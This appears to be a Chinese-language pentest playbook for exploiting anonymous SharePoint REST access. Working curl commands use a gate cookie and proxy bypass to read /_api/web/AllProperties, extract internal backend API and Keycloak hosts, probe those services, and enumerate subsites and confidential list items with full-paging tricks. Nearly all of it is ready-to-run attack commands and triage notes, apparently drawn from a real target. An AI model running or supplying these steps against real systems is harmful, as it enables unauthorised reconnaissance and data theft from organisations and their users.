# SharePoint /_api/web/AllProperties 匿名属性包 → 内部后端 API 地图

## 前置
- 目标为 SharePoint（on-prem 2013/2016/2019 或 SE）发布站点，`/_api/` 公网可达。
- 站点对匿名开放（`currentuser` = null）。前置 CDN/反向代理常以某个 cookie 作准入（本例 `security=true`），**不带时全站 302 回首页** —— 第一道坑。
- 必须直连源站或绕开企业代理/fake-ip（`curl --noproxy '*'` 或 `--resolve <host>:443:<origin-ip>`），否则 TLS/SNI 落到错误后端。
- 全程只读。

## 步骤 0：确认匿名
```bash
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  -H 'Accept: application/json;odata=verbose' \
  'https://<T>/_api/web/currentuser'
# {"d":{"CurrentUser":null}} => 匿名成立
```

## 步骤 1：一发定性 —— AllProperties
```bash
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  -H 'Accept: application/json;odata=verbose' \
  'https://<T>/_api/web/AllProperties' -o allprops.json
```
判据：
- `200` + JSON，`d.__metadata.type` = `SP.WebAllProperties`；
- 正文出现 `urlapi*` / `url*` 形式的键，值是内部主机 URL（实测样本 25 个：`urlapinis`、`urlapipix`、`urlkeycloakjs`、`urlenviodearquivos`、`urlapiportabilidadeconta` …）；
- 另可见 `allowdesigner`、`vti_associategroups`、`__PageLayouts`、站群组 id 等配置。

这等于零成本拿到「内部服务目录」：业务 API 网关、统一登录（Keycloak）、文件上传、白标门户、可移植性服务等。

## 步骤 2：提取后端主机清单
```bash
python3 - <<'PY'
import json
d = json.load(open('allprops.json'))['d']
for k, v in sorted(d.items()):
    if isinstance(v, str) and k.lower().startswith(('urlapi', 'url')) and v.startswith('http'):
        print(k, '=', v)
PY
```

## 步骤 3：证明清单是真实攻击面（只读探活）
```bash
# 3a 挑无鉴权的配置端点
curl -sS --noproxy '*' -H 'Accept: application/json' \
  'https://<backend-host>/<svc>/api/parametros'
# 200 + JSON 配置数组/对象 => 该后端匿名可读，地图有效

# 3b 需要 token 的端点判型
curl -sS --noproxy '*' -H 'Accept: application/json' \
  'https://<backend-host>/<svc>/api/beneficiarios'
# 无 token-sso -> 400 {"Error":"Token Nulo"}；假 token -> 422；说明鉴权存在但端点确实存在

# 3c 佐证匿名面：SharePoint Web Services WSDL
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  'https://<T>/<subsite>/_vti_bin/Lists.asmx?WSDL' -o lists.wsdl
# 200 + text/xml + <wsdl:definitions>
```

## 步骤 4（可选，同站数据面）—— 站群与子站列表匿名枚举
```bash
# 站群枚举：一次拿几百个子站
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  'https://<T>/_api/web/webinfos?$select=ServerRelativeUrl,Title' -o webinfos.json
# 判据：200；Title 里常见 "#INTERNO.CONFIDENCIAL" 一类密级标注（密级标注本身就是发现点）

# 子站列表清单
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  'https://<T>/<subsite>/_api/web/lists?$select=Title,ItemCount,BaseTemplate,Hidden'

# 读真实值：必须带 $expand=FieldValuesAsText
curl -sk --noproxy '*' -H 'Cookie: security=true' \
  "https://<T>/<subsite>/_api/web/lists/getbytitle('<List>')/items?\$top=2&\$expand=FieldValuesAsText"
```
全量翻页方法见 kb 1416：`$orderby=Id&$skiptoken=Paged=TRUE&p_ID=<上一页末 Id>`，`$top` 上限 250，**不带 skiptoken 永远重复第一页**。

## 失败原因 / 误判
- **302 回首页**：缺前置准入 cookie（本例 `security=true`），先抓首页 `Set-Cookie`。
- **401/403 + WWW-Authenticate: NTLM/Bearer**：站点未开匿名，本条不适用。
- **200 但返回 HTML**：SPA 回落或反代改写；`grep '"d":{"__metadata"'` 确认是否真 JSON。
- **JSON 只有 `__metadata` 无业务键**：该 web 匿名属性集被裁剪，改打子站 `/subsite/_api/web/AllProperties` 或 `/_api/web`。
- **代理/企业 TLS 中间盒**：必须 `--noproxy '*'` 或 `--resolve` 钉源站。

## 价值边界
纯读泄露：内部服务基址、Keycloak/上传/门户域名、PageLayouts、站群组 id、匿名列表数据。**不构成写入或接管**；写面判定（`POST /_api/contextinfo` 取 digest → `POST items`，302 即写被拒）见 kb 1416。若 AllProperties 出现数据库连接串/密钥，升级为更高危并单独登记。